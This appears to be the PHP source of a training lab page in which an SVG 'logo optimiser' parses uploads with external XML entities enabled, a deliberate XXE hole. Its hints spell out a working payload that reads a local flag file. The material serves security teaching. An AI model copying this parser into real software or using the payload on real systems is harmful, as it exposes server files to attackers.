<?php
require __DIR__.'/../lib.php';
$slug  = 'svgxxe';
$store = lab_store(__DIR__);
$msg = '';
$preview = null;

// --- the "logo optimiser" parses the uploaded SVG as XML with external entities
// enabled, then shows the text it finds. Classic XXE sink. ---------------------------
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['logo'])) {
    $data = @file_get_contents($_FILES['logo']['tmp_name']);
    if ($data === false || $data === '') {
        $msg = reject_panel('Upload failed — choose an SVG.');
    } else {
        // Intentionally vulnerable: resolve external entities (file:// included).
        libxml_set_external_entity_loader(function ($public, $system, $context) {
            return $system ? @fopen($system, 'r') : null;
        });
        $dom = new DOMDocument();
        $ok = @$dom->loadXML($data, LIBXML_DTDLOAD | LIBXML_NOENT | LIBXML_NOWARNING | LIBXML_NOERROR);
        if ($ok) {
            $preview = trim($dom->textContent);
            $msg = stored_panel('/u_svgxxe/store/', 'Logo processed. Extracted text shown below.');
        } else {
            $msg = reject_panel('That does not parse as SVG/XML.');
        }
    }
}

$css = ':root{--accent:#a3e635;--accent-d:#6a9417}';
doc_open('VectorLab', $css);
?>
<div class="lab">
  <div class="scene">
    <svg viewBox="0 0 1040 150" width="100%" height="150" preserveAspectRatio="xMidYMid slice">
      <rect width="1040" height="150" fill="#131a06"/>
      <?php for($i=0;$i<8;$i++){ $x=60+$i*120; ?>
      <g transform="translate(<?=$x?>,36)">
        <polygon points="40,0 80,24 80,66 40,90 0,66 0,24" fill="#1c2a0a" stroke="#6a9417"/>
        <circle cx="40" cy="45" r="16" fill="none" stroke="#a3e635" stroke-width="3"/>
        <path d="M24 45 L40 29 L56 45 L40 61 Z" fill="#6a9417"/>
      </g>
      <?php } ?>
    </svg>
  </div>

  <div class="app">
    <div class="apphead">
      <div class="logo">◆</div>
      <div><h1>VectorLab</h1><div class="tagline">brand kit · upload your logo (SVG) to optimise it</div></div>
      <span class="state <?=is_solved($slug)?'solved':''?>"><?=is_solved($slug)?'solved ✓':'unsolved'?></span>
    </div>

    <?=objective('The optimiser reads the text inside your SVG. Make it read <code>/flags/svgxxe.flag</code> instead and show it back to you — no code execution needed.')?>

    <form class="uform" method="post" enctype="multipart/form-data">
      <input type="file" name="logo" accept=".svg,image/svg+xml" required>
      <button class="btn">Optimise logo</button>
    </form>
    <?=$msg?>

    <?php if ($preview !== null): ?>
      <div class="result ok"><div class="muted">Extracted text</div>
        <div class="mono" style="margin-top:4px;white-space:pre-wrap;color:var(--soft)"><?=htmlspecialchars($preview)?></div></div>
    <?php endif; ?>

    <?=hints_block([
      'An SVG is just XML. The optimiser parses it and echoes whatever text nodes it contains.',
      'XML lets you declare an external entity that points at a local file, then reference it inside a <code>&lt;text&gt;</code> element.',
      'Upload: <code>&lt;?xml version="1.0"?&gt;&lt;!DOCTYPE svg [&lt;!ENTITY xxe SYSTEM "file:///flags/svgxxe.flag"&gt;]&gt;&lt;svg xmlns="http://www.w3.org/2000/svg"&gt;&lt;text&gt;&amp;xxe;&lt;/text&gt;&lt;/svg&gt;</code>',
    ])?>

    <?=submit_form($slug)?>
    <a class="back" href="/">← all labs</a>
  </div>
</div>
<?php doc_close();
